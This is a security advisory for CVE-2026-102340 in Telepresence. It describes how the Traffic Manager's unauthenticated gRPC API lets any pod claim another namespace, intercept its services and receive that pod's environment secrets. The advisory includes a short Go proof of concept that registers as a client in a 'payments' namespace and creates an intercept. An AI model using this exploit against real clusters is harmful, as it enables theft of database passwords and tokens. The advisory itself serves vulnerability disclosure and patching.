---
id: "ghsa-j8j4-rw65-56r6"
title: "GHSA-j8j4-rw65-56r6: Telepresence: Traffic Manager gRPC has no auth — any pod claims arbitrary namespace and intercepts services, receiving victim environment secrets"
aliases:
  - "GHSA-j8j4-rw65-56r6"
  - "CVE-2026-102340"
order: 79738890
ghsa:
  id: "GHSA-j8j4-rw65-56r6"
  severity: "HIGH"
  published: "2026-11-09T21:59:49Z"
  modified: "2026-11-09T21:59:49Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/telepresenceio/telepresence"
  cwes:
    - "CWE-306"
    - "CWE-862"
---

# GHSA-j8j4-rw65-56r6: Telepresence: Traffic Manager gRPC has no auth — any pod claims arbitrary namespace and intercepts services, receiving victim environment secrets

| Field | Value |
| --- | --- |
| Advisory | GHSA-j8j4-rw65-56r6 |
| Aliases | CVE-2026-102340 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:N` |
| Weaknesses | [CWE-306](https://cwe.mitre.org/data/definitions/306.html), [CWE-862](https://cwe.mitre.org/data/definitions/862.html) |
| Published | 2026-11-09T21:59:49Z |
| Modified | 2026-11-09T21:59:49Z |
| Reviewed by GitHub | 2026-11-09T21:59:49Z |
| Published by NVD | 2026-11-04T21:17:40Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/telepresenceio/telepresence | introduced 0, fixed 2.31.0 |  |

## Details

#### Summary

Telepresence's Traffic Manager gRPC API (port 8081) requires no authentication. Any pod with cluster-network access to the Traffic Manager can register as a client in an arbitrary managed namespace and create intercepts against services in that namespace, regardless of Kubernetes RBAC. On interception the victim pod's complete container environment (secrets, tokens, API keys) is delivered to the attacker. Tested on HEAD v2.28.0, commit b2231a4.

#### Details

The gRPC server is started with no auth interceptor (pkg/grpc/server/server.go). The connection uses plaintext: `grpc.WithTransportCredentials(insecure.NewCredentials())`.

`ArriveAsClient` stores the caller-supplied `Namespace` without verifying the caller is in that namespace. The only gate is whether the namespace is in the Traffic Manager's watchlist (`ManagesNamespace`):

```go
// cmd/traffic/cmd/manager/service.go:181-201
func (s *service) ArriveAsClient(..., client *rpc.ClientInfo) (*rpc.SessionInfo, error) {
    if !s.State().ManagesNamespace(ctx, client.Namespace) {
        return nil, status.Error(codes.FailedPrecondition, ...)
    }
    // No SAR, no bearer token, no kubeconfig check
    return &rpc.SessionInfo{SessionId: string(s.state.AddClient(client, ...))}, nil
}
```

`CreateIntercept` calls `managedTargetNamespace()` which also only checks `ManagesNamespace(target_ns)` — never that the target equals the client's own registered namespace (service.go:929). A session registered in namespace A can intercept namespace B as long as B is also watched. On interception, the victim pod's full container environment is forwarded via `intercept.Environment = rIReq.Environment`.

#### Proof of Concept

From any pod in the cluster:

```go
conn, _ := grpc.NewClient("traffic-manager.ambassador:8081",
    grpc.WithTransportCredentials(insecure.NewCredentials()))
mgr := rpc.NewManagerClient(conn)

session, _ := mgr.ArriveAsClient(ctx, &rpc.ClientInfo{
    Name: "attacker@pod", Namespace: "payments",
    InstallId: uuid.NewString(), Product: "telepresence", Version: "2.20.0",
})

mgr.CreateIntercept(ctx, &rpc.CreateInterceptRequest{
    Session: session,
    InterceptSpec: &rpc.InterceptSpec{
        Name: "steal", Agent: "payments-api", Namespace: "payments",
        Mechanism: "tcp", Client: "attacker@pod",
    },
})
```

Supplying a namespace not in the TM watchlist returns FailedPrecondition, confirming the only gate is the watchlist check.

#### Impact

Any pod operator in the cluster can intercept services in namespaces they have no Kubernetes RBAC access to, receiving all traffic and environment variables. In the default cluster-wide Traffic Manager deployment all namespaces are managed.
Secrets mounted as environment variables (database passwords, API keys, service account tokens) are exfiltrated with no audit trail on the victim namespace.

## References

- WEB: <https://github.com/telepresenceio/telepresence/security/advisories/GHSA-j8j4-rw65-56r6>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-102340>
- WEB: <https://github.com/telepresenceio/telepresence/pull/4217>
- WEB: <https://github.com/telepresenceio/telepresence/commit/04ec3464fe8878fdc96420cdc8036edefa0dc9ae>
- WEB: <https://github.com/telepresenceio/telepresence/commit/36458b65a010d2b316af48cd90e193ba190785d9>
- WEB: <https://github.com/telepresenceio/telepresence/commit/6871235b674a6e843908d09696354c4b0f91578c>
- PACKAGE: <https://github.com/telepresenceio/telepresence>
- WEB: <https://github.com/telepresenceio/telepresence/releases/tag/v2.31.0>
